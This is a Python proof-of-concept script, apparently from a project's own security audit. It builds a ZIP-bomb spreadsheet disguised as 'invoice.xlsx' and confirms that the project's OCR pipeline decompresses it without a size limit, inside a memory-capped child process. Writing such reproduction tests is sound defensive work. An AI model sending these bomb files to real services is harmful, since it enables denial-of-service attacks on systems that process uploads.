"""D5: an attached .xlsx is decompressed into memory with no size limit.

`_xlsx_widen_columns` (pipeline/ocr/extract.py) calls `zin.read()` on xl/sharedStrings.xml
and on every member before LibreOffice runs, so a small ZIP bomb makes the pipeline process
allocate ~1000x the file size. The child is capped at 3 GiB so this can't hurt the machine.

usage: uv run --no-project python -I tests/poc/d_xlsx_zip_bomb.py
"""

import os
import resource
import subprocess
import sys
import tempfile
import time
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
GIB = 1 << 30


def build(path: Path, size: int) -> None:
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("xl/workbook.xml", "<workbook/>")
        z.writestr("xl/worksheets/sheet1.xml", "<worksheet/>")
        with z.open("xl/sharedStrings.xml", "w", force_zip64=True) as f:
            chunk = b" " * (16 << 20)
            for _ in range(size // len(chunk)):
                f.write(chunk)


CHILD = r"""
import resource, sys, time
sys.path.insert(0, sys.argv[2])
resource.setrlimit(resource.RLIMIT_AS, (3 << 30, 3 << 30))
from pipeline.ocr.adapter import ocr_file, OcrFailed
t = time.time()
try:
    ocr_file(sys.argv[1]); outcome = "read"
except OcrFailed as e:
    outcome = f"refused: {e}"
except MemoryError:
    outcome = "MemoryError"
peak = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss * 1024
print(f"{outcome} | peak RSS {peak / (1 << 20):.0f} MiB | {time.time() - t:.1f} s")
"""

with tempfile.TemporaryDirectory() as td:
    bomb = Path(td) / "invoice.xlsx"
    build(bomb, GIB)
    small = bomb.stat().st_size
    print(f"bomb: {small / 1024:.0f} KiB on disk, 1024 MiB inside")
    r = subprocess.run([sys.executable, "-I", "-c", CHILD, str(bomb), str(ROOT)],
                       capture_output=True, text=True, timeout=600)
    out = (r.stdout + r.stderr).strip().splitlines()[-1] if (r.stdout + r.stderr).strip() else f"exit {r.returncode}"
    print("pipeline:", out)
    peak_mib = float(out.split("peak RSS ")[1].split(" MiB")[0]) if "peak RSS" in out else 0
    ok = peak_mib > 900
    print(f"\n=== D5 xlsx zip bomb: {'REPRODUCED' if ok else 'not reproduced'} "
          f"({small / 1024:.0f} KiB file -> {peak_mib:.0f} MiB in the pipeline process, ~{peak_mib * (1 << 20) / small:.0f}x)")
